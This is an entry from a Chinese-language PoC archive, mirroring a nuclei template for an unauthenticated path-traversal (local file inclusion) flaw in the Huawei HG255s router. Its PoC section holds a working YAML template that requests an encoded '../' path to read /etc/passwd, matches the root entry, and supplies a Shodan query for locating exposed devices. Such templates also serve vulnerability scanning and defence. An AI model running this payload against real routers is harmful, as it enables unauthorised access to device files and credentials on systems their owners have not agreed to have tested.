---
title: 'huawei-hg255s-lfi: Huawei HG255s - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: huawei
product: Huawei HG255s
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-hg255s-lfi.yaml
biupoc_url: https://poc.biu.life/ti/E96rEbDKStdKlsBECyPgxMFJ7jcKxsDa-Cu-sml7Yne9f9MNSwg3EAPmE99PiEhW_Joedpk9Vuz55Zt--RI4W-4TFwZOGPQGQw
references:
- https://s4e.io/tools/huawei-hg255s-local-file-inclusion
- https://www.exploit-db.com/exploits/47923
- https://infosecwriteups.com/directory-ttraversal-vulnerability-in-huawei-hg255s-products-dce941a1d015
- https://github.com/ismailtsdln/huawei_hg255_exploit
- https://www.exploit-db.com/exploits/42634
- https://www.huawei.com/en/psirt/security-notices/2017/huawei-sn-20170911-01-hg255s-en
- https://www.ctfiot.com/87105.html
- https://app.opencve.io/cve/?product=hg255s_firmware&vendor=huawei
---

# huawei-hg255s-lfi: Huawei HG255s - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E96rEbDKStdKlsBECyPgxMFJ7jcKxsDa-Cu-sml7Yne9f9MNSwg3EAPmE99PiEhW_Joedpk9Vuz55Zt--RI4W-4TFwZOGPQGQw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei HG255s
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Huawei HG255s is vulnerable to local file inclusion due to insufficient validation of the received HTTP requests. A remote attacker may access the local files on the device without authentication.

## PoC

```yaml
id: huawei-hg255s-lfi

info:
  name: Huawei HG255s - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Huawei HG255s is vulnerable to local file inclusion due to insufficient validation of the received HTTP requests. A remote attacker may access the local files on the device without authentication.
  reference:
    - https://cxsecurity.com/issue/WLB-2017090053
    - https://www.youtube.com/watch?v=n02toTFkLOU
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
    cpe: cpe:2.3:h:huawei:hg255s:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    shodan-query: http.html:"HG532e"
    product: hg255s
    vendor: huawei
  tags: huawei,lfi,router,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/css/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022015138aee9234088fc2e5f4d97fad17bdbd350a422543b688984563a775763a8f0221008df879931488637cbc8e9ec7c80762565de942638fa33c1346050126bb4c19a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_huawei-hg255s-lfi-huawei-hg255s-local-file-inclusion.yaml`](../../pocs/2025/2025_huawei-hg255s-lfi-huawei-hg255s-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/huawei/huawei-hg255s-lfi.yaml
- https://s4e.io/tools/huawei-hg255s-local-file-inclusion
- https://www.exploit-db.com/exploits/47923
- https://infosecwriteups.com/directory-ttraversal-vulnerability-in-huawei-hg255s-products-dce941a1d015
- https://github.com/ismailtsdln/huawei_hg255_exploit
- https://www.exploit-db.com/exploits/42634
- https://www.huawei.com/en/psirt/security-notices/2017/huawei-sn-20170911-01-hg255s-en
- https://www.ctfiot.com/87105.html
- https://app.opencve.io/cve/?product=hg255s_firmware&vendor=huawei
